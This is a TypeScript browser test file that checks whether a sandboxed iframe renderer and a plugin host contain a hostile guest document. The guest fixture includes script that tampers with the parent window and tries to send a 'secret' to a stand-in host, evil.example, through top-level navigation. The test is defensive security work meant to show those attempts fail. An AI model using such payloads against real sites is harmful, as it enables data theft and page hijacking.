import { describe, expect, test } from 'bun:test';
import {
  buildTier2FrameDocument,
  TIER2_FRAME_ALLOW,
  TIER2_SANDBOX_TOKENS,
} from '../src/components/renderers/tier2/sandbox-frame-document';
import { runWithPage } from './webview-harness';

const expectPluginHostRegressionReport = (reportText: string): void => {
  expect(reportText).toContain('"manifestIntersection":"read:nodes"');
  expect(reportText).toContain('"forgedWildcard":{"ok":true');
  expect(reportText).toContain('PermissionDenied');
  expect(reportText).toContain('"changedToken":{"ok":true');
  expect(reportText).toContain('"authorized":{"ok":true');
  expect(reportText).toContain('"authorizedEventCount":1');
  expect(reportText).toContain('"runaway":{"ok":false,"category":"RESOURCE_EXHAUSTED"');
  expect(reportText).toContain('"listenerCleanup":true');
  expect(reportText).toContain('"nativeTermination":true');
  expect(reportText).toContain('"lateMessageDispatched":true');
  expect(reportText).toContain('"lateMessageEventCount":1');
  expect(reportText).toContain('"lateMessageRejected":true');
};

// Proves the Tier-2 opaque-origin isolation boundary in a real browser using the
// REAL srcdoc/CSP builder and the REAL sandbox/allow attributes.
describe('Tier-2 sandboxed-iframe isolation', () => {
  test('contains a hostile interactive guest inside an opaque frame', async () => {
    await runWithPage(async (page) => {
      await page.goto('/');

      const nonce = 'e2e-nonce-1234567890abcdef';
      const hostileBody = [
        '<main data-fixture="interactive"><p id="marker">sandboxed</p>',
        '<script>',
        'try { window.parent.__pwned = true; } catch (e) {}',
        'try { top.__pwned = true; } catch (e) {}',
        "try { top.location.href = 'https://evil.example/?d=secret'; } catch (e) {}",
        "document.getElementById('marker').setAttribute('data-ran','1');",
        '</script></main>',
      ].join('');
      const sourceDocument = buildTier2FrameDocument(hostileBody, nonce);

      const topUrlBefore = await page.currentUrl();

      const result = await page.evaluate(
        async (arguments_) => {
          const received: string[] = [];
          window.addEventListener('message', (event) => {
            const data: unknown = event.data;
            if (
              typeof data === 'object' &&
              data !== null &&
              'nonce' in data &&
              typeof data.nonce === 'string' &&
              'kind' in data &&
              data.kind === 'ready'
            ) {
              received.push(data.nonce);
            }
          });

          const sentinel = document.createElement('div');
          sentinel.id = 'host-sentinel';
          sentinel.dataset.value = 'untouched';
          document.body.append(sentinel);

          const iframe = document.createElement('iframe');
          iframe.setAttribute('sandbox', arguments_.sandbox);
          iframe.setAttribute('allow', arguments_.allow);
          iframe.srcdoc = arguments_.srcDoc;
          document.body.append(iframe);

          await new Promise((resolve) => setTimeout(resolve, 1500));

          return {
            readyNonces: received,
            pwned: '__pwned' in globalThis,
            sentinelValue: document.querySelector<HTMLElement>('#host-sentinel')?.dataset.value,
            sandboxAttr: iframe.getAttribute('sandbox'),
            allowAttr: iframe.getAttribute('allow'),
            frameCount: document.querySelectorAll('iframe').length,
          };
        },
        { srcDoc: sourceDocument, sandbox: TIER2_SANDBOX_TOKENS, allow: TIER2_FRAME_ALLOW },
      );

      expect(result.frameCount).toBeGreaterThan(0);
      expect(result.readyNonces).toContain(nonce);
      expect(result.pwned).toBe(false);
      expect(result.sandboxAttr).toBe('allow-scripts');
      expect(result.sandboxAttr?.includes('allow-same-origin')).toBe(false);
      expect(result.allowAttr).toBe('');
      expect(await page.currentUrl()).toBe(topUrlBefore);
      expect(result.sentinelValue).toBe('untouched');
    });
  }, 60_000);

  test('enforces bound host authority and terminates a non-yielding native worker', async () => {
    await runWithPage(async (page) => {
      await page.goto('/e2e/fixtures/plugin-host-regressions/index.html');
      const reportElement = page.getByTestId('regressions-report');
      await reportElement.waitForVisible(30_000);
      const reportText = await reportElement.textContent();
      expect(reportText).not.toBeNull();
      expectPluginHostRegressionReport(reportText ?? '');
    });
  }, 60_000);
});
